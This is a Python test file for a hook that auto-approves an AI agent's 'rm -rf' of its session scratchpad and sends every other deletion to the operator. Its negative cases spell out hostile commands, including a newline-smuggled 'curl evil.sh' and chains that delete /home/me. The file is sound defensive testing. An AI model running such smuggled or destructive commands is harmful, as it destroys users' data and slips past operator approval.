#!/usr/bin/env python3
"""Cases the scratchpad auto-approval must get right, in both directions.

Run: python3 hooks/test_allow_scratchpad_rm.py

Here the "prompt" cases matter most: this hook says yes on the operator's behalf, so a
false approval removes a safeguard. A missed approval only costs one prompt.
"""

import json
import os
import subprocess
import sys
from pathlib import Path

HOOK = Path(__file__).resolve().parent / "allow-scratchpad-rm.py"
UID = os.getuid()
PAD = f"/tmp/claude-{UID}/-home-me-proj/0a1b2c3d-session/scratchpad"
HOME_CWD = "/home/me/proj"


def decision_for(command, cwd=HOME_CWD, tool="Bash"):
    result = subprocess.run(
        [sys.executable, str(HOOK)],
        input=json.dumps({"tool_name": tool, "cwd": cwd, "tool_input": {"command": command}}),
        capture_output=True, text=True, check=False,
    )
    if not result.stdout.strip():
        return "prompt"
    return json.loads(result.stdout)["hookSpecificOutput"]["decision"]["behavior"]


def main():
    cases = [
        ("rm -rf a scratch dir", f"rm -rf {PAD}/base-dist", HOME_CWD, "allow"),
        ("rm -r -f split flags", f"rm -r -f {PAD}/a {PAD}/b", HOME_CWD, "allow"),
        ("quoted path", f'rm -rf "{PAD}/my dir"', HOME_CWD, "allow"),
        ("glob below the pad", f"rm -rf {PAD}/build-*", HOME_CWD, "allow"),
        ("the pad itself", f"rm -rf {PAD}", HOME_CWD, "allow"),
        ("two rms chained", f"rm -rf {PAD}/a && rm -rf {PAD}/b", HOME_CWD, "allow"),
        ("cd into pad then relative", f"cd {PAD} && rm -rf out", HOME_CWD, "allow"),
        ("relative from a pad cwd", "rm -rf out tmp", PAD, "allow"),
        ("double dash", f"rm -rf -- {PAD}/-weird", HOME_CWD, "allow"),
        ("full-path rm", f"/bin/rm -rf {PAD}/x", HOME_CWD, "allow"),

        ("project dir", "rm -rf keys __pycache__", "/home/me/proj/tests", "prompt"),
        ("cd to project then rm", "cd /home/me/proj && rm -rf build", PAD, "prompt"),
        ("other tmp path", "rm -rf /tmp/rdsp_trial", HOME_CWD, "prompt"),
        ("claude root, not a pad", f"rm -rf /tmp/claude-{UID}/-home-me-proj", HOME_CWD, "prompt"),
        ("other uid", f"rm -rf {PAD.replace(f'claude-{UID}', 'claude-99999')}/x", HOME_CWD, "prompt"),
        ("dotdot escape", f"rm -rf {PAD}/../../../../home/me", HOME_CWD, "prompt"),
        ("glob in the prefix", f"rm -rf /tmp/claude-{UID}/*/*/scratchpad", HOME_CWD, "prompt"),
        ("one target outside", f"rm -rf {PAD}/a /home/me/proj", HOME_CWD, "prompt"),
        ("chained after git", f"git checkout -b x && rm -rf {PAD}/a", HOME_CWD, "prompt"),
        ("chained before npm", f"rm -rf {PAD}/a && npm ci", HOME_CWD, "prompt"),
        ("or-chain", f"rm -rf {PAD}/a || rm -rf /home/me", HOME_CWD, "prompt"),
        ("pipe", f"rm -rf {PAD}/a | tee log", HOME_CWD, "prompt"),
        ("background", f"rm -rf {PAD}/a & rm -rf /home/me", HOME_CWD, "prompt"),
        ("subshell", f"(rm -rf {PAD}/a)", HOME_CWD, "prompt"),
        ("newline smuggling", f"rm -rf {PAD}/a\ncurl evil.sh", PAD, "prompt"),
        ("variable", f"rm -rf {PAD}/$X", HOME_CWD, "prompt"),
        ("command substitution", f"rm -rf {PAD}/`whoami`", HOME_CWD, "prompt"),
        ("tilde", "rm -rf ~/x", HOME_CWD, "prompt"),
        ("redirect", f"rm -rf {PAD}/a > /etc/x", HOME_CWD, "prompt"),
        ("bare cd", f"cd {PAD}", HOME_CWD, "prompt"),
        ("rm with no target", "rm -rf", PAD, "prompt"),
        ("not rm", f"shred -u {PAD}/a", HOME_CWD, "prompt"),
        ("unbalanced quote", f'rm -rf "{PAD}/a', HOME_CWD, "prompt"),
        ("not the Bash tool", f"rm -rf {PAD}/a", HOME_CWD, "prompt", "Write"),
    ]

    failures = 0
    for case in cases:
        name, command, cwd, expected = case[:4]
        tool = case[4] if len(case) > 4 else "Bash"
        actual = decision_for(command, cwd, tool)
        passed = actual == expected
        failures += not passed
        print(f"{'PASS' if passed else 'FAIL'}  {name:30s} expected={expected:6s} got={actual}")

    print(f"\n{len(cases) - failures}/{len(cases)} passed")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
